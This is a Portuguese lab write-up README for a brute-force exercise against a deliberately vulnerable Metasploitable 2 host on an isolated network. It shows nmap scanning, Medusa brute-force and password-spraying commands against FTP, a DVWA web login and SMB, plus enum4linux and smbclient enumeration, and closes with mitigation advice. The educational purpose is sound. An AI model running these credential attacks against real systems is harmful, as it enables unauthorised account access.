# Simulação de Força Bruta e Enumeração com Kali Linux e Medusa

Laboratório prático do desafio da DIO em rede *host-only* (`192.168.56.0/24`) com **Kali Linux** e **Metasploitable 2** (`192.168.56.101`).

> Uso exclusivamente educacional e em ambiente de laboratório isolado.

## Estrutura
- `README.md`: documentação do laboratório
- `wordlists`: `users.txt`, `pass.txt`, `smb_users.txt` e `senhas_spray.txt`
- `images`: `01-nmap-servicos.png` a `05-medusa-smb-e-smbclient.png`

## 1. Reconhecimento (`nmap`)
```bash
nmap -sV -p 21,22,80,445,139 192.168.56.101
```
![Varredura Nmap](images/01-nmap-servicos.png)

Portas abertas identificadas: `21/tcp` (FTP), `22/tcp` (SSH), `80/tcp` (HTTP), `139/tcp` e `445/tcp` (SMB).

## 2. Força Bruta em FTP (`medusa`)
```bash
echo -e 'user\nmsfadmin\nadmin\nroot' > users.txt
echo -e '123456\npassword\nqwerty\nmsfadmin' > pass.txt
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
```
![Medusa FTP](images/02-medusa-ftp.png)

Acesso válido encontrado para `msfadmin` / `msfadmin`.

## 3. Formulário Web / DVWA (`medusa`)
```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m 'FAIL=Login failed' -t 6
```
![Medusa HTTP DVWA](images/03-medusa-http-dvwa.png)

Ocorreram avisos de parâmetros e múltiplos acertos que exigem validação manual da resposta HTTP para evitar falsos positivos.

## 4. Enumeração SMB e *Password Spraying*
```bash
enum4linux -a 192.168.56.101 | tee enum4_output.txt
echo -e 'user\nmsfadmin\nservice' > smb_users.txt
echo -e 'password\n123456\nWelcome123\nmsfadmin' > senhas_spray.txt
medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
smbclient -L //192.168.56.101 -U msfadmin
```
![enum4linux](images/04-enum4linux.png)
![Medusa SMB e smbclient](images/05-medusa-smb-e-smbclient.png)

`enum4linux` salvou a saída em `enum4_output.txt`, o Medusa (`smbnt`) validou `msfadmin` / `msfadmin` e o `smbclient -L` listou as partilhas (`print$`, `tmp`, `opt`, `IPC$`, `ADMIN$`, `msfadmin`).

## 5. Mitigação
- Eliminar credenciais padrão e usar senhas fortes e únicas.
- Aplicar *rate limiting*, bloqueio temporário e MFA quando possível.
- Desativar serviços desnecessários, restringir partilhas SMB e isolar redes de teste.
